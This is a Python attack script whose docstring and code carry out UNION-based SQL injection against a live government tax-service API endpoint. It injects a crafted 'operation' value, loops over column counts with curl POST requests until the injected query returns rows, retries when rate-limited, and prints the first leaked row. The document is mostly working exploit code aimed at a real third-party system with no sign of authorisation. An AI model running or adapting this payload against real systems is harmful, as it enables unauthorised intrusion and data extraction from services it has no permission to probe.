"""Find the column count of the query that SearchDataAction executes.

`operation` is spliced into the WHERE clause of the payerseek query, so a UNION
can be appended to it.  The backing store is PostgreSQL (proven by the function
set the server accepts), and PostgreSQL requires both branches of a UNION to
expose the same number of columns; the request therefore fails with a SQL error
until the count matches.  The payload keeps the trailing bind as a valid operand
and uses a PostgreSQL row source (`dual` does not exist in PostgreSQL):

    operation = "= 'x' UNION SELECT <cols> FROM (SELECT 1) t WHERE '1'='1' OR '1' ="
    ->  ... WHERE <column> = 'x' UNION SELECT <cols> FROM (SELECT 1) t WHERE '1'='1' OR '1' = <bind>

Usage:
  python3 tools/grp/union_sweep.py [--max 40]
"""
import argparse
import json
import subprocess
import sys
import time

URL = "https://grp.nalog.gov.by/api/grp-public/grp/dispatch/SearchDataAction"
TAIL = "WHERE '1'='1' OR '1' ="


def probe(op, name="Владимир", unp="100235551", tries=5):
    body = json.dumps({"unp": unp, "name": name, "operation": op}, ensure_ascii=False)
    for _ in range(tries):
        p = subprocess.run(
            ["curl", "-sSk", "-m", "60", "-X", "POST", "-H", "Content-Type: application/json",
             "-d", body, URL],
            capture_output=True,
        )
        raw = p.stdout
        if raw.startswith(b"Too many"):
            time.sleep(3.0)
            continue
        try:
            doc = json.loads(raw)
        except Exception:
            return {"status": "non-json"}
        if doc.get("status") == 500:
            return {"status": 500}
        if doc.get("status") == 400:
            return {"status": 400, "message": str(doc.get("message"))[:80]}
        rows = doc.get("payerSeeks") or []
        return {"status": 200, "rows": len(rows), "first": rows[0] if rows else None}
    return {"status": "429"}


def main():
    ap = argparse.ArgumentParser()
    ap.add_argument("--max", type=int, default=24)
    ap.add_argument("--gap", type=float, default=1.5)
    args = ap.parse_args()

    for n in range(1, args.max + 1):
        cols = ", ".join(["1"] * n)
        op = f"= 'x' UNION SELECT {cols} FROM (SELECT 1) t {TAIL}"
        result = probe(op)
        flag = "  <== COLUMN COUNT MATCHED" if result.get("status") == 200 else ""
        print(f"ncols={n:<3} {result.get('status')} rows={result.get('rows')}{flag}", flush=True)
        if result.get("status") == 200:
            print(json.dumps(result.get("first"), ensure_ascii=False), flush=True)
            return 0
        time.sleep(args.gap)
    return 1


if __name__ == "__main__":
    raise SystemExit(main())
